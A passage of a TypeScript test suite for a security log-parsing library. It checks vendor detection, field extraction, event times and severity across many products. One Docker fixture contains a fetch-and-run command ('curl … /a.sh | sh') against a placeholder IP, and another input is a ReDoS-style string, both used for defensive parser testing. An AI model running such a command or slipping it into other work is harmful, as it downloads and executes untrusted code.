    ["NetWitness", JSON.stringify({ netwitness: true, alert_name: "Suspicious DNS",
      session_id: "9f2b", device_class: "Firewall", source_ip: "10.0.0.1",
      destination_ip: "10.0.0.2", score: 80, decoder_source: "decoder-01" })],
    ["Datto", JSON.stringify({ alertType: "Agent Offline", deviceName: "CLIENT-SRV-01",
      siteName: "Acme Corp", severity: "critical",
      description: "Backup agent has not checked in for 26 hours" })],
    ["Umbrella", JSON.stringify({ domain: "evil.example", action: "BLOCKED",
      identities: ["jrivera"], categories: ["Malware"] })],
  ];
  for (const [what, line] of keep) {
    const r: any = parseLogLine(line);
    ok(String(r?.parserUsed ?? "") !== "json" && String(r?.parserUsed ?? "") !== "raw",
      `3bt: ${what} still claims its own records after the tightening (got ${r?.parserUsed})`);
  }
}


// ── 3bu. Five more from a realistic-record batch ───────────────────────────
{
  // Arista EOS emits the SAME %FACILITY-severity-MNEMONIC shape as Cisco IOS,
  // and the Cisco parser runs first, so an Arista switch was reported as Cisco
  // with source "cisco-mlag". MLAG is Arista's own terminology — Cisco's
  // equivalent is vPC — so it identifies the vendor even when the line never
  // says "Arista".
  const mlag: any = parseLogLine("2026-08-24T10:10:00Z sw-core-02 Mlag: %MLAG-3-STATUS_CHANGE: MLAG peer link is down, local interface Port-Channel1000");
  ok(/arista/i.test(String(mlag?.source ?? "")),
    `3bu: an Arista MLAG event is not reported as Cisco (got ${mlag?.source})`);
  // …and genuine Cisco syslog must still route to Cisco.
  const ios: any = parseLogLine("2026-08-24T10:11:00Z rtr-core-01 %SEC_LOGIN-4-LOGIN_FAILED: Login failed [user: admin] [Source: 203.0.113.44]");
  ok(/cisco/i.test(String(ios?.source ?? "")),
    `3bu: genuine Cisco syslog is unaffected (got ${ios?.source})`);

  const ax: any = parseLogLine(JSON.stringify({ axonius: true, adapter: "aws_adapter",
    device_name: "prod-web-01", hostname: "prod-web-01.acme.com",
    enforcement: "Missing EDR Agent", severity: "high", compliance_status: "fail",
    tags: ["prod", "internet-facing"] }));
  ok(!/qualys/i.test(String(ax?.source ?? "")),
    `3bu: an asset-inventory record is not Qualys Policy Compliance — compliance_status is universal (got ${ax?.source})`);

  // Salesforce Shield: the row count is the exfiltration signal, and the
  // threshold read only the Bulk API's spelling, so a report export of 42,100
  // rows never reached it.
  const sf: any = parseLogLine(JSON.stringify({ salesforce: true, EVENT_TYPE: "ReportExport",
    TIMESTAMP_DERIVED: "2026-08-24T10:55:00Z", USER_ID: "005x0000001",
    USER_NAME: "jrivera@acme.com", CLIENT_IP: "203.0.113.44", NUMBER_OF_ROWS: 42100,
    REPORT_ID: "00Ox0000004", REPORT_DESCRIPTION: "All Contacts Export" }));
  ok(/rows=42100/.test(String(sf?.message ?? "")),
    `3bu: Salesforce — a ReportExport carries NUMBER_OF_ROWS, not ROWS_PROCESSED (got ${sf?.message})`);
  ok(sf?.level === "warn",
    `3bu: Salesforce — 42,100 rows leaving in one export is not informational (got ${sf?.level})`);
  ok(!/^allow$/i.test(String(sf?.action ?? "")),
    `3bu: Salesforce — a successful export is not "allow"; the operation is what a rule keys on (got ${sf?.action})`);
  // …but for a LOGIN, allow/deny genuinely IS the outcome. An earlier
  // invariant pins that; asserting it here too keeps the two from drifting.
  const sfLogin: any = parseLogLine(JSON.stringify({ EVENT_TYPE: "Login",
    USER_ID: "005x0000001", USER_NAME: "jrivera@acme.com",
    LOGIN_STATUS: "LOGIN_NO_ERROR", CLIENT_IP: "203.0.113.44" }));
  ok(sfLogin?.action === "allow",
    `3bu: Salesforce — a successful LOGIN is still an allow (got ${sfLogin?.action})`);

  // Area 1: the recipient is the party inside the organisation.
  const a1: any = parseLogLine(JSON.stringify({ area1: true, alert_id: "9f2b",
    detection: "BEC", disposition: "MALICIOUS", final_disposition: "MALICIOUS",
    sender: "ceo@acme-corp.example", recipients: ["cfo@acme.com"], subject: "Urgent",
    policy_action: "QUARANTINE", sender_ip: "203.0.113.9" }));
  ok(a1?.user === "cfo@acme.com",
    `3bu: Area 1 — the sender on a BEC is an attacker address, not a principal of the tenant (got ${a1?.user})`);
  ok(/ceo@acme-corp\.example/.test(String(a1?.message ?? "")) && /Urgent/.test(String(a1?.message ?? "")),
    `3bu: Area 1 — who sent it and what it claimed to be are the record (got ${a1?.message})`);
}


// ── 3bv. How much of the library is proven against a REAL record ───────────
// The gap list counts identities the corpus never runs. That is the optimistic
// number: of the identities it DOES run, most are exercised only by a synthetic
// probe — a line built from the parser's own gate literals, with placeholder
// values. Those probes cannot catch anything this session has been finding,
// because a fixture invented to satisfy a gate will always satisfy it. Twice
// now one has actively ratified a defect: the SSM gate looked justified because
// {eventType:"v1",sessionId:"v1"} passed it, and 516 "unclaimed" markers turned
// out to be fixture-invented keys no product emits.
//
// So this reports both numbers, and ratchets the one that matters.
{
  const corpusDir2 = path.join(process.cwd(), "tests/fixtures/parser-corpus");
  const all: Array<{ line: string; synth: boolean }> = [];
  for (const f of fs.readdirSync(corpusDir2)) {
    if (!f.endsWith(".json")) continue;
    let j: any; try { j = JSON.parse(fs.readFileSync(path.join(corpusDir2, f), "utf8")); } catch { continue; }
    for (const c of (Array.isArray(j) ? j : (j.cases || j.lines || []))) {
      const l = typeof c === "string" ? c : c?.line;
      if (typeof l !== "string" || !l.trim()) continue;
      // A synthetic probe: placeholder values, or a bare marker+version pair,
      // or the generated "status=ok user=jdoe" shape.
      const synth = /"v1"/.test(l)
        || /status=ok user=jdoe/.test(l)
        || /severity=high msg="test event"/.test(l)
        || /user=jdoe src_ip=203\.0\.113\.5 dst_ip=10\.0\.0\.8/.test(l);
      all.push({ line: l, synth });
    }
  }
  const realistic = new Set<string>(), synthetic = new Set<string>();
  for (const { line, synth } of all) {
    let r: any; try { r = parseLogLine(line); } catch { continue; }
    const pu = String(r?.parserUsed ?? ""); if (!pu) continue;
    (synth ? synthetic : realistic).add(pu);
  }
  for (const p of realistic) synthetic.delete(p);

  // May only grow. Every realistic record added to the corpus raises it, and
  // this is the only coverage number that means a parser has been proven
  // against something a product actually sends.
  const REALISTIC_FLOOR = 777;
  ok(realistic.size >= REALISTIC_FLOOR,
    `3bv: identities proven against a REALISTIC record ${realistic.size} >= floor ${REALISTIC_FLOOR}`);
  // The vacuity guard: if the synthetic classifier ever matches everything, the
  // floor above would be trivially satisfiable at zero.
  ok(synthetic.size > 0 && realistic.size > 0,
    `3bv: the realistic/synthetic split is meaningful (realistic ${realistic.size}, synthetic-only ${synthetic.size})`);
  console.log(`\n  proven against a real record: ${realistic.size} identities` +
    ` | synthetic probe only: ${synthetic.size} | never run: see gap list`);
}


// ── 3bw. Five products read on their own documented field names ────────────
// Every fix here keys on a name the vendor's own documentation uses. That
// distinction matters: three of these products were unparsed, and the tempting
// fix was to accept the `{vendor: true}` marker my probe records carried — a
// marker no product sends. That would have added to the fixture-invented-gate
// class 3bv exists to measure, so each gate keys on a real field instead.
{
  // Snowflake QUERY_HISTORY. Volume and a superuser role are what make a query
  // worth looking at, and neither was read.
  const sf: any = parseLogLine(JSON.stringify({ snowflake: true, QUERY_ID: "9f2b",
    QUERY_TYPE: "SELECT", USER_NAME: "SVC_ETL", ROLE_NAME: "ACCOUNTADMIN",
    WAREHOUSE_NAME: "COMPUTE_WH", DATABASE_NAME: "PROD", SCHEMA_NAME: "FINANCE",
    ROWS_PRODUCED: 4210000, BYTES_SCANNED: 8400000000,
    EXECUTION_STATUS: "SUCCESS", CLIENT_IP: "203.0.113.44" }));
  ok(sf?.user === "SVC_ETL" && sf?.sourceIp === "203.0.113.44",
    `3bw: Snowflake — USER_NAME and CLIENT_IP are the column names (user=${sf?.user})`);
  ok(sf?.level === "warn",
    `3bw: Snowflake — 4.21M rows under ACCOUNTADMIN is not informational (got ${sf?.level})`);
  ok(/rows=4210000/.test(String(sf?.message ?? "")) && /role=ACCOUNTADMIN/.test(String(sf?.message ?? "")),
    `3bw: Snowflake — the volume and the role are the record (got ${sf?.message})`);
  // A small query under a normal role must stay quiet, or the signal is worthless.
  const small: any = parseLogLine(JSON.stringify({ snowflake: true, QUERY_ID: "9f2c",
    QUERY_TYPE: "SELECT", USER_NAME: "analyst", ROLE_NAME: "REPORTER",
    ROWS_PRODUCED: 12, EXECUTION_STATUS: "SUCCESS" }));
  ok(small?.level === "info",
    `3bw: Snowflake — an ordinary query stays at info (got ${small?.level})`);

  // Kong's http-log plugin emits request.uri, not request.url.
  const kong: any = parseLogLine(JSON.stringify({ kong: true,
    request: { method: "POST", uri: "/api/v1/keys", size: 512 },
    response: { status: 401, size: 128 }, client_ip: "203.0.113.9",
    route: { id: "9f2b" }, service: { name: "keys-api" },
    consumer: { username: "partner-integration" } }));
  ok(String(kong?.source ?? "") === "kong",
    `3bw: Kong — request.uri is the plugin's own spelling (got ${kong?.parserUsed})`);
  ok(/\/api\/v1\/keys/.test(String(kong?.message ?? "")),
    `3bw: Kong — the path must not render as "undefined" (got ${kong?.message})`);

  // Webex Events API: actorOrgId, not orgId.
  const wbx: any = parseLogLine(JSON.stringify({ webex: true, eventType: "files.download",
    actorId: "Y2lzY29", actorEmail: "jrivera@acme.com", actorOrgId: "acme",
    data: { fileName: "Q4-board-deck.pptx", spaceName: "Board Private",
      externalShare: true }, ipAddress: "203.0.113.44" }));
  ok(/webex/i.test(String(wbx?.source ?? "")),
    `3bw: Webex — the Events API names it actorOrgId (got ${wbx?.parserUsed})`);
  ok(/Q4-board-deck\.pptx/.test(String(wbx?.message ?? "")) && wbx?.level !== "info",
    `3bw: Webex — a file leaving a private space externally is the record (got ${wbx?.message})`);

  // Oracle E-Business Suite had no parser at all.
  const ebs: any = parseLogLine('2026-08-25T10:25:00Z ebs01 ORACLE-EBS: MODULE=FND_USER_PKG ACTION=UPDATE USER_NAME=SYSADMIN RESP=System Administrator TARGET_USER=JRIVERA CHANGE=RESPONSIBILITY_ADDED VALUE="Payables Super User" IP=10.4.2.19');
  ok(/oracle-ebs/i.test(String(ebs?.source ?? "")),
    `3bw: Oracle EBS — MODULE=FND_ is its own namespace and identifies it (got ${ebs?.parserUsed})`);
  ok(/target=JRIVERA/.test(String(ebs?.message ?? "")) && /Payables Super User/.test(String(ebs?.message ?? "")),
    `3bw: Oracle EBS — the account changed and the privilege granted ARE the record (got ${ebs?.message})`);
  ok(ebs?.user === "SYSADMIN",
    `3bw: Oracle EBS — the operator is the actor; the account changed is named in the message, not the user column (got ${ebs?.user})`);
  ok(ebs?.level !== "info",
    `3bw: Oracle EBS — granting a finance responsibility is a segregation-of-duties event (got ${ebs?.level})`);
}


// ── 3ba. Event time, not ingest time ───────────────────────────────────────
// 355 parser bodies write `timestamp: new Date()`. That LOOKS like every one of
// them stamps ingest time and discards the event's own — which would silently
// re-order the timeline an analyst reads. It is not what happens: the dispatch
// layer supplies the extracted event time. This scan holds that true, because
// the day it stops being true, 355 parsers break at once and nothing else in
// the suite would notice.
{
  const dir = path.join(process.cwd(), "tests/fixtures/parser-corpus");
  const corpusLines: string[] = [];
  for (const f of fs.readdirSync(dir)) {
    if (!f.endsWith(".json")) continue;
    let j: any; try { j = JSON.parse(fs.readFileSync(path.join(dir, f), "utf8")); } catch { continue; }
    for (const c of (Array.isArray(j) ? j : (j.cases || j.lines || []))) {
      const l = typeof c === "string" ? c : c?.line;
      if (typeof l === "string" && l.trim()) corpusLines.push(l);
    }
  }
  const ISO = /\b(\d{4}-\d{2}-\d{2}[T ]\d{2}:\d{2}:\d{2}(?:\.\d+)?(?:Z|[+-]\d{2}:?\d{2})?)\b/;
  // This scan was ISO-only, and skipped anything it could not match before it
  // compared — so two whole wire formats that state their time unambiguously
  // sat outside it and were stamped with ingest time while it printed "0
  // parsers ingest-stamping": Cisco NX-OS `YYYY Mon DD HH:MM:SS`, and C
  // `ctime()` as Apache, osquery and Oracle emit it. Not a false green — the
  // check was honest about what it probed — but a blind spot exactly where the
  // defect lived.
  //
  // The expectation stays INDEPENDENT of the code under test: `Date.parse` is
  // V8's own parser, never `extractTimestamp`, because a probe that derives
  // `want` from the thing it is checking cannot fail. Zoneless forms get an
  // explicit "Z" so the oracle is the product's documented UTC convention
  // rather than whatever zone the runner happens to sit in.
  const YEAR_FIRST = /(?:^|[>\s])((?:19|20)\d{2}\s+[A-Z][a-z]{2}\s+\d{1,2}\s+\d{2}:\d{2}:\d{2})(?:\.\d+)?/;
  const CTIME = /\b(?:Mon|Tue|Wed|Thu|Fri|Sat|Sun)\s+([A-Z][a-z]{2}\s+\d{1,2}\s+\d{2}:\d{2}:\d{2})(?:\.\d+)?\s+((?:19|20)\d{2})\b(?:\s+(UTC|GMT|[+-]\d{2}:?\d{2}))?/;
  const wantOf = (l: string): number => {
    const iso = ISO.exec(l);
    if (iso) return Date.parse(iso[1]);
    const yf = YEAR_FIRST.exec(l);
    if (yf) return Date.parse(`${yf[1]} UTC`);
    const ct = CTIME.exec(l);
    if (ct) {
      const z = ct[3] && ct[3] !== "UTC" && ct[3] !== "GMT" ? ct[3] : "UTC";
      return Date.parse(`${ct[1]} ${ct[2]} ${z}`);
    }
    return NaN;
  };
  const now = Date.now();
  let probed = 0;
  const offenders = new Map<string, number>();
  for (const l of corpusLines) {
    const want = wantOf(l);
    if (!Number.isFinite(want)) continue;
    // If the line's own time is close to now, ingest-stamping is indistinguishable.
    if (Math.abs(now - want) < 6 * 3600 * 1000) continue;
    let r: any;
    try { r = parseLogLine(l); } catch { continue; }
    const pu = String(r?.parserUsed ?? "");
    if (!pu || pu === "raw" || pu === "error") continue;
    probed++;
    const got = Date.parse(new Date(r.timestamp).toISOString());
    if (Math.abs(got - want) <= 2000) continue;          // event time honoured
    if (Math.abs(got - now) > 10 * 60 * 1000) continue;  // some third time — a different bug
    offenders.set(pu, (offenders.get(pu) ?? 0) + 1);
  }
  // Vacuity guard: a scan that probed nothing must fail, not pass quietly.
  ok(probed >= 200,
    `3ba: the event-time scan actually ran (probed ${probed} records carrying an unambiguous event time)`);
  ok(offenders.size === 0,
    `3ba: no parser replaces the event's own time with ingest time (${[...offenders.keys()].slice(0, 6).join(", ")})`);
  console.log(`\n  event time: ${probed} dated records probed, ${offenders.size} parsers ingest-stamping`);
}

// ── 3bx. What the record already said, in a column ─────────────────────────
// Four defects with one shape: the value was present, spelled the way the
// vendor spells it, and the code was looking for a different spelling — or for
// nothing at all. None of these needed a new parser; each needed a field to be
// read.
{
  // A Citrix ShareFile audit row. Its own JSON gate keys on `sharefile_audit_event`
  // / `product: "sharefile"` / `vendor: "citrix"`, none of which ShareFile emits,
  // so a real row falls through to the generic JSON fallback. That fallback is
  // therefore the last chance to keep the actor, and it dropped both the actor
  // and the address over CASING: it read `ipAddress` but not `IpAddress`, and
  // `user` but not `UserEmail`.
  const sf: any = parseLogLine(JSON.stringify({ EventType: "Download",
    UserEmail: "n.harper@acme.com", FileName: "2026-Q3-forecast.xlsx",
    IpAddress: "198.51.100.77", CreatorEmail: "n.harper@acme.com",
    ShareType: "Anonymous", EventDate: "2026-08-20T09:25:00Z" }));
  ok(sf?.user === "n.harper@acme.com",
    `3bx: an actor spelled UserEmail is still an actor (got ${sf?.user})`);
  ok(sf?.sourceIp === "198.51.100.77",
    `3bx: IpAddress and ipAddress differ by one capital letter, not in meaning (got ${sf?.sourceIp})`);
  // The Microsoft spelling, same defect, different parser. Log Analytics
  // flattens SigninLogs / AuditLogs into table columns, and the Azure parser —
  // which claims this record on operationName — only ever looked inside
  // `properties`, so the flattened form lost both the account and the address.
  const upn: any = parseLogLine(JSON.stringify({ operationName: "Consent to application",
    UserPrincipalName: "svc-integration@acme.com", IPAddress: "203.0.113.7",
    resultDescription: "granted", eventTime: "2026-08-20T09:30:00Z" }));
  ok(upn?.user === "svc-integration@acme.com" && upn?.sourceIp === "203.0.113.7",
    `3bx: UserPrincipalName/IPAddress name the principal and the address (user=${upn?.user} ip=${upn?.sourceIp})`);
  // An ID is NOT promoted to the user column. A wrong principal is worse than
  // an absent one: an empty field cannot be counted, a fabricated one is
  // treated as a real account.
  const idOnly: any = parseLogLine(JSON.stringify({ EventType: "Download",
    UserId: "a91f-33e2", AccountId: "0042", FileName: "x.pdf",
    EventDate: "2026-08-20T09:31:00Z" }));
  ok(!idOnly?.user,
    `3bx: an opaque UserId is not an actor name (got ${idOnly?.user})`);

  // `Result=Failed` — the tense every Windows and Hyper-V event writes. The
  // outcome list named only `failure`, so the failed record carried NO outcome
  // while its successful sibling carried one.
  const failed: any = parseLogLine('<134>Aug 20 09:16:41 hv-node-03 Microsoft-Windows-Hyper-V-VMMS: EventID=19060 VirtualMachineName=dc01 Operation=Export Result=Failed');
  ok(failed?.fields?.outcome === "failure",
    `3bx: Result=Failed is a failure, not an absence (got ${JSON.stringify(failed?.fields?.outcome)})`);
  const succeeded: any = parseLogLine('<134>Aug 20 09:15:02 hv-node-03 Microsoft-Windows-Hyper-V-VMMS: EventID=19100 VirtualMachineName=finance-app-02 Operation=Checkpoint Result=Success');
  ok(succeeded?.fields?.outcome === "success",
    `3bx: Result=Success still reads as success (got ${JSON.stringify(succeeded?.fields?.outcome)})`);
  // The value ends at a word boundary. A bare `fail` alternative would have
  // matched `failover`, turning a healthy HA transition into a failure.
  const failover: any = parseLogLine('<134>Aug 20 09:14:22 hv-node-03 Microsoft-Windows-Hyper-V-Worker: EventID=18500 VirtualMachineName=prod-failover-db01 GuestOSType=Windows Result=Success');
  ok(failover?.fields?.outcome === "success",
    `3bx: a VM named prod-failover-db01 did not fail (got ${JSON.stringify(failover?.fields?.outcome)})`);
  // Exporting a domain controller is a full offline copy of its disks, and with
  // them every credential in the domain. The VM being acted on has to be a
  // field, not a phrase inside the message.
  ok(String(failed?.fields?.vmName) === "dc01",
    `3bx: the machine a Hyper-V event acted on is a column (got ${failed?.fields?.vmName})`);

  // GitLab Runner. A rejected poll names neither job nor project, and the
  // message appended both keys anyway — "forbidden job= project=" reads to a
  // human as "the job and project are blank" rather than absent.
  const poll: any = parseLogLine('Aug 20 09:21:03 ci-runner-07 gitlab-runner[2211]: level=error msg="Checking for jobs... forbidden" runner=fd3aXk2q status=403');
  ok(!/job=\s|job=$|project=\s|project=$/.test(String(poll?.message ?? "")),
    `3bx: GitLab Runner does not render an empty assignment (got ${poll?.message})`);
  ok(poll?.fields?.runnerId === "fd3aXk2q" && poll?.fields?.status === 403,
    `3bx: a 403 from the coordinator names WHICH runner is locked out (got ${JSON.stringify(poll?.fields)})`);
  const job: any = parseLogLine('Aug 20 09:20:11 ci-runner-07 gitlab-runner[2211]: level=warning msg="Job failed: exit status 1" job=421337 project=1811 runner=fd3aXk2q');
  ok(job?.fields?.jobId === "421337" && job?.fields?.projectId === "1811",
    `3bx: the CI job and project are pivotable, not prose (got ${JSON.stringify(job?.fields)})`);
}

// ── 3by. A parser that claims a record it cannot read ──────────────────────
// Three of these four are the same defect: a gate wide enough to match another
// product's record, which then reports that record under the wrong vendor's
// name. That is worse than leaving it unparsed — an unparsed line is visibly
// unparsed, while a mislabelled one is a confident, wrong answer.
{
  // `ENS ` sat in the McAfee/Trellix entry guard under /i with no left
  // boundary, so it matched the TAIL of any word ending in "ens" before a
  // space. An HAProxy access log ending `"POST /v1/tokens HTTP/2.0"` was
  // claimed and rendered as `McAfee event ` — empty message, source
  // `mcafee-ens`, category web_filtering — for a load balancer's 401.
  const hap: any = parseLogLine('<134>Aug 20 11:18:02 lb01 haproxy[2311]: 203.0.113.44:51234 [20/Aug/2026:11:18:02.114] https-in api-backend/api-2 0/0/1/12/13 401 512 - - ---- 21/21/0/1/0 0/0 "POST /v1/tokens HTTP/2.0"');
  ok(!/mcafee|trellix/i.test(String(hap?.source ?? "") + String(hap?.parserUsed ?? "")),
    `3by: a word ending in "ens" is not an endpoint security product (got ${hap?.parserUsed}/${hap?.source})`);
  ok(/401/.test(String(hap?.message ?? "")),
    `3by: the status the load balancer returned survives (got ${hap?.message})`);
  // A genuine ENS record must still be claimed — the boundary is the fix, not
  // the removal.
  const ens: any = parseLogLine('<134>Aug 20 11:19:00 epo01 EPOEvent: ProductName=ENS ThreatName="EICAR test file" ThreatType=test TargetHostName=WKS-22 TargetUserName=jrivera ThreatActionTaken=deleted');
  ok(/mcafee|trellix|ens/i.test(String(ens?.source ?? "")),
    `3by: a real ENS threat event is still claimed (got ${ens?.parserUsed}/${ens?.source})`);

  // The Skyhigh CASB gate read "any JSON with a type, an app and a user".
  // A Netskope DLP alert — carrying Netskope's own `ccl`, `dlp_incident_id`
  // and `dlp_rule` — matched it and was reported as coming from Skyhigh, with
  // `srcip` dropped on the way.
  const ns: any = parseLogLine(JSON.stringify({ timestamp: 1787000280, alert_type: "DLP",
    type: "nspolicy", user: "n.okafor@acme.com", srcip: "10.4.9.22", app: "Google Drive",
    activity: "Upload", object: "customer-export.csv", dlp_rule: "PII-Block",
    dlp_incident_id: "77", action: "block", severity: "high", ccl: "medium" }));
  ok(/netskope/i.test(String(ns?.source ?? "")),
    `3by: a record naming Netskope's own fields is a Netskope record (got ${ns?.parserUsed}/${ns?.source})`);
  ok(ns?.sourceIp === "10.4.9.22",
    `3by: srcip is where a CASB says the access came from (got ${ns?.sourceIp})`);
  ok(/PII-Block/.test(String(ns?.message ?? "")) && /customer-export\.csv/.test(String(ns?.message ?? "")),
    `3by: the rule that fired and the object it fired on are the record (got ${ns?.message})`);
  // Skyhigh's own shape still parses, and an absent field is no longer rendered
  // as a policy literally named "?".
  const sky: any = parseLogLine(JSON.stringify({ timestamp: "2026-08-20T11:15:00Z",
    type: "threat", service: "Office365", user: "d.park@acme.com",
    policy_name: "Anomalous Download", severity: "high", src_ip: "203.0.113.31" }));
  ok(/skyhigh/i.test(String(sky?.source ?? "")) && sky?.sourceIp === "203.0.113.31",
    `3by: Skyhigh's documented shape still parses, with its address (got ${sky?.parserUsed} ip=${sky?.sourceIp})`);
  ok(!/[="]\?["\s]|=\?$/.test(String(sky?.message ?? "")),
    `3by: an absent field is absent, not a value of "?" (got ${sky?.message})`);

  // The Apache-combined user-agent fallback accepted any trailing quoted string
  // that merely CONTAINED "curl". A Docker exec line filed the container's
  // command as the request's user agent.
  const dkr: any = parseLogLine('<134>Aug 20 11:24:00 node-7 dockerd[1122]: time="2026-08-20T11:24:00.114Z" level=info msg="Container exec started" container=8f21ab9c exec=abc privileged=true user=root cmd="/bin/sh -c curl http://203.0.113.66/a.sh | sh"');
  ok(!dkr?.fields?.userAgent,
    `3by: a shell command that mentions curl is not a user agent (got ${dkr?.fields?.userAgent})`);
  // …and a real one is still read, or the tightening cost more than it saved.
  const web: any = parseLogLine('<134>Aug 20 11:31:00 app-3 nginx: 10.1.1.5 - - [20/Aug/2026:11:31:00 +0000] "GET /screens HTTP/1.1" 200 91 "-" "curl/7.68.0"');
  ok(String(web?.fields?.userAgent ?? "") === "curl/7.68.0",
    `3by: curl/7.68.0 is still a user agent (got ${web?.fields?.userAgent})`);

  // Salesforce asserted an outcome the record never stated, and dropped the one
  // account a LoginAs is about.
  const exp: any = parseLogLine(JSON.stringify({ EVENT_TYPE: "ReportExport",
    TIMESTAMP_DERIVED: "2026-08-20T11:02:00.000Z", USER_ID: "005A0000001abcd",
    USER_NAME: "cmoreno@acme.com", CLIENT_IP: "203.0.113.51", REPORT_ID: "00OA0000005xyz" }));
  ok(!/status=ok/.test(String(exp?.message ?? "")),
    `3by: an export that stated no status does not report status=ok (got ${exp?.message})`);
  const las: any = parseLogLine(JSON.stringify({ EVENT_TYPE: "LoginAs",
    TIMESTAMP_DERIVED: "2026-08-20T11:04:00.000Z", USER_ID: "005A0000001abcd",
    USER_NAME: "admin@acme.com", DELEGATED_USER_NAME: "ceo@acme.com",
    CLIENT_IP: "203.0.113.51", LOGIN_STATUS: "LOGIN_NO_ERROR" }));
  ok(/ceo@acme\.com/.test(String(las?.message ?? "")) && las?.fields?.targetUser === "ceo@acme.com",
    `3by: the account a LoginAs was performed AS is the content of the event (got ${las?.message})`);
  ok(las?.user === "admin@acme.com",
    `3by: the operator stays in the user column; the impersonated account is the target (got ${las?.user})`);
  ok(las?.level === "warn",
    `3by: an admin opening a session as another user is distinguishable from that user's own login (got ${las?.level})`);
  // A plain login is untouched by the impersonation rule.
  const lgn: any = parseLogLine(JSON.stringify({ EVENT_TYPE: "Login",
    TIMESTAMP_DERIVED: "2026-08-20T11:05:00.000Z", USER_ID: "005A0000001abcd",
    USER_NAME: "cmoreno@acme.com", CLIENT_IP: "203.0.113.51", LOGIN_STATUS: "LOGIN_NO_ERROR" }));
  ok(lgn?.level === "info",
    `3by: an ordinary successful login stays at info (got ${lgn?.level})`);
}

// ── 3bz. Three products that state it and were not read ────────────────────
// Each of these writes the answer in its own documented format, and the parser
// stopped at the envelope.
{
  // Zscaler NSS web feed. `cip` is its name for the client address — only the
  // FIREWALL feed's `csip` was read — and `reason`/`dlpdict`/`dlpeng` are the
  // whole content of a DLP block. Zscaler also writes the literal "None" into
  // a field with no value, which was being rendered as though it were one.
  const zs: any = parseLogLine(JSON.stringify({ sourcetype: "zscalernss-web",
    event: { datetime: "2026-08-20 11:14:00", login: "n.okafor@acme.com",
      cip: "10.4.9.22", sip: "104.18.2.1", url: "drive.google.com/upload",
      urlcategory: "File Host", action: "Blocked", reason: "DLP Rule: PII-Block",
      dlpdict: "SSN", dlpeng: "Default", filetype: "csv", reqsize: 4400000,
      department: "Finance", threatname: "None" } }));
  ok(zs?.sourceIp === "10.4.9.22",
    `3bz: the web feed's client address is cip, and it was never read (got ${zs?.sourceIp})`);
  ok(/PII-Block/.test(String(zs?.message ?? "")) && /SSN/.test(String(zs?.message ?? "")),
    `3bz: the rule and the dictionary that matched ARE the block (got ${zs?.message})`);
  ok(!/\bNone\b/.test(String(zs?.message ?? "")),
    `3bz: "None" is Zscaler's spelling of absent, not a threat name (got ${zs?.message})`);
  // A real threat name is still reported.
  const zsT: any = parseLogLine(JSON.stringify({ sourcetype: "zscalernss-web",
    event: { datetime: "2026-08-20 11:15:00", login: "n.okafor@acme.com", cip: "10.4.9.22",
      url: "cdn.example/i.js", action: "Blocked", threatname: "JS.Downloader.Gen", reason: "Malware" } }));
  ok(/JS\.Downloader\.Gen/.test(String(zsT?.message ?? "")),
    `3bz: a real threat name survives the placeholder filter (got ${zsT?.message})`);

  // pgaudit's payload is a documented CSV, and none of it was read: the class,
  // the command and the table touched were prose, and the record had no action.
  const pga: any = parseLogLine('2026-08-20 11:20:11.442 UTC [4412] acme_app@proddb LOG:  AUDIT: SESSION,3,1,READ,SELECT,TABLE,public.cardholders,"SELECT pan, exp FROM public.cardholders",<not logged>');
  ok(pga?.fields?.auditClass === "READ" && pga?.fields?.command === "SELECT",
    `3bz: pgaudit states the statement class and the command (got ${JSON.stringify(pga?.fields)})`);
  ok(pga?.fields?.objectName === "public.cardholders",
    `3bz: the table touched is the object a rule groups by (got ${pga?.fields?.objectName})`);
  ok(String(pga?.fields?.statement ?? "").startsWith("SELECT pan, exp"),
    `3bz: the quoted STATEMENT contains commas and must survive the split (got ${pga?.fields?.statement})`);
  ok(pga?.action === "select",
    `3bz: the command is a better action than the generic "statement" (got ${pga?.action})`);
  // A plain PG log line is untouched — the pgaudit path must not claim it.
  const plain: any = parseLogLine('2026-08-20 11:21:00.100 UTC [4413] app@proddb LOG:  connection authorized: user=app database=proddb host=10.4.2.9 port=5432');
  ok(plain?.parserUsed === "postgresql" && !plain?.fields?.auditClass,
    `3bz: an ordinary PostgreSQL line is not read as pgaudit (got ${JSON.stringify(plain?.fields)})`);
  // The splitter is hand-written precisely because a quote-aware regex over
  // attacker-supplied SQL is the shape this repo keeps a ReDoS gate for. Two
  // bounds hold it: the platform's oversized-token guard refuses a pathological
  // line before any parser sees it, and the splitter is a single linear pass
  // over what does get through.
  const evil = '2026-08-20 11:22:00.000 UTC [4414] app@proddb LOG:  AUDIT: SESSION,4,1,READ,SELECT,TABLE,public.t,"'
    + '","'.repeat(200) + '",<not logged>';
  const t0 = Date.now();
  let evilOut: any; try { evilOut = parseLogLine(evil); } catch { evilOut = null; }
  const dt = Date.now() - t0;
  ok(dt < 1000 && evilOut?.parserUsed === "postgresql",
    `3bz: 200 quoted segments still parse, in linear time (${dt}ms, ${evilOut?.parserUsed})`);
  const huge: any = parseLogLine('2026-08-20 11:22:00.000 UTC [4414] app@proddb LOG:  AUDIT: SESSION,4,1,READ,SELECT,TABLE,public.t,"'
    + '","'.repeat(20000) + '",<not logged>');
  ok(huge?.parserUsed === "raw-oversized-token",
    `3bz: a pathological line is refused before any parser reads it (got ${huge?.parserUsed})`);

  // mongod grades its severities by log verbosity, not by security: an
  // authentication failure is "I", the same letter as everything else it says.
  const mf: any = parseLogLine(JSON.stringify({ t: { $date: "2026-08-20T11:22:00.113+00:00" },
    s: "I", c: "ACCESS", id: 20249, ctx: "conn88", msg: "Authentication failed",
    attr: { mechanism: "SCRAM-SHA-256", speculative: false, principalName: "reporting",
      authenticationDatabase: "admin", remote: "203.0.113.66:44120",
      error: "AuthenticationFailed: SCRAM authentication failed" } }));
  ok(mf?.fields?.outcome === "failure",
    `3bz: a failed authentication states its outcome (got ${JSON.stringify(mf?.fields)})`);
  ok(mf?.level !== "info",
    `3bz: a failed authentication is distinguishable from a successful one (got ${mf?.level})`);
  ok(/SCRAM-SHA-256/.test(String(mf?.message ?? "")) && /db=admin/.test(String(mf?.message ?? "")),
    `3bz: the mechanism and the database attempted are in the record (got ${mf?.message})`);
  ok(mf?.sourceIp === "203.0.113.66",
    `3bz: attr.remote names where the attempt came from (got ${mf?.sourceIp})`);
  // An ordinary informational mongod record is untouched.
  const mi: any = parseLogLine(JSON.stringify({ t: { $date: "2026-08-20T11:23:00.000+00:00" },
    s: "I", c: "NETWORK", id: 22943, ctx: "listener", msg: "Connection accepted",
